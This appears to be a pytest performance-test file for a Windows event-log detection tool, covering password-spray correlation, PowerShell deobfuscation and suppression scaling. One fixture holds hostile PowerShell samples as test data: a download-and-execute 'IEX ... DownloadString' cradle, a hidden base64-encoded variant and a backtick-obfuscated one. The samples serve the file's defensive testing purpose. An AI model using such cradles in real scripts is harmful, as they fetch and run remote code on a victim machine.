"""Performance guards.

These assert the *shape* of the cost, not wall-clock (CI machines vary), by
checking that a big input completes under a generous ceiling. The password-spray
rule was O(n^2) and would hang for minutes on a busy domain controller; this
locks in the linear rewrite.
"""

from __future__ import annotations

import time
from datetime import datetime, timedelta

import pytest

pytestmark = pytest.mark.performance

from config import DetectionConfig
from detections import _corr_password_spray, run_detections
from models import NormalizedEvent

BASE = datetime(2024, 1, 1)
CFG = DetectionConfig()


def _failures(n, ip="10.0.0.1", accounts=60):
    return [NormalizedEvent(timestamp=BASE + timedelta(seconds=i), event_id=4625,
                            username=f"u{i % accounts}", source_ip=ip, logon_type="3",
                            host="DC", record_id=i) for i in range(n)]


def test_password_spray_handles_30k_events_quickly():
    """30k failures from one busy source must finish well under a second.
    The old O(n^2) version needed ~30s for this."""
    events = _failures(30000)
    start = time.perf_counter()
    _corr_password_spray(events, CFG)
    elapsed = time.perf_counter() - start
    assert elapsed < 3.0, f"spray rule too slow ({elapsed:.2f}s) -- likely quadratic again"


def test_password_spray_scales_sub_quadratically():
    def timed(n):
        evs = _failures(n)
        t = time.perf_counter()
        _corr_password_spray(evs, CFG)
        return time.perf_counter() - t

    t1 = timed(8000) or 1e-6
    t2 = timed(16000)
    # Linear ~2x; quadratic ~4x. Allow generous headroom for noise; fail on quadratic.
    assert t2 / t1 < 3.2, f"doubling input scaled {t2 / t1:.1f}x (quadratic suspected)"


def test_full_pipeline_on_10k_events_completes():
    events = _failures(10000, accounts=200)
    start = time.perf_counter()
    active, _ = run_detections(events, CFG)
    elapsed = time.perf_counter() - start
    assert elapsed < 5.0, f"full pipeline too slow ({elapsed:.2f}s)"
    assert active


# =========================================================================
# Deobfuscation + suppression must stay linear
# =========================================================================

def _powershell_events(n):
    import base64
    payload = base64.b64encode(
        "IEX (New-Object Net.WebClient).DownloadString('http://x')".encode("utf-16-le")
    ).decode()
    cmds = [
        "Get-Service | Where-Object {$_.Status -eq 'Running'}",
        f"powershell -nop -w hidden -enc {payload}",
        "I`E`X (New-Object Net.We`bClient).Download`String('http://x')",
    ]
    return [NormalizedEvent(timestamp=BASE + timedelta(seconds=i), event_id=4104, host="H",
                            command_line=cmds[i % 3], record_id=i,
                            raw={"ScriptBlockText": cmds[i % 3]})
            for i in range(n)]


def test_deobfuscation_pipeline_handles_20k_events():
    """Deobfuscation runs on every command, so it must not dominate runtime."""
    events = _powershell_events(20000)
    start = time.perf_counter()
    run_detections(events, CFG)
    elapsed = time.perf_counter() - start
    assert elapsed < 10.0, f"deobfuscation pipeline too slow ({elapsed:.1f}s)"


def test_suppression_is_not_quadratic():
    """Suppression must scale with the evidence actually referenced, not with
    findings-squared.

    This asserts an OPERATION COUNT, not wall-clock time. An earlier version of
    this test compared runtimes and failed intermittently under load -- a flaky
    test is worse than no test, because it trains people to ignore red builds.
    A naive parent-vs-child scan performs len(parents) * len(children)
    comparisons; the indexed version performs a small multiple of the number of
    suppressible findings.
    """
    from detections import suppression_comparison_count

    def comparisons(n):
        run_detections(_powershell_events(n), CFG)
        return suppression_comparison_count()

    small, large = comparisons(2000), comparisons(8000)

    # 4x the input must not cause anything close to 16x the work.
    assert large <= small * 6, (
        f"suppression comparisons grew {large / max(small, 1):.1f}x for 4x input "
        "(quadratic behaviour suspected)"
    )
    # And the absolute count must stay proportional to the findings, not their square.
    findings = len(run_detections(_powershell_events(8000), CFG)[0])
    assert large <= findings * 10, (
        f"{large} comparisons for {findings} findings is disproportionate"
    )


def test_deobfuscation_result_is_cached():
    """The same command is inspected by several rules; decode it once."""
    from deobfuscate import deobfuscate
    cmd = "powershell -nop -w hidden -enc QQBBAEEAQQBBAEEAQQBBAEEAQQBBAEEAQQBB"
    first = deobfuscate(cmd)
    second = deobfuscate(cmd)
    assert first is second, "identical input should hit the cache"
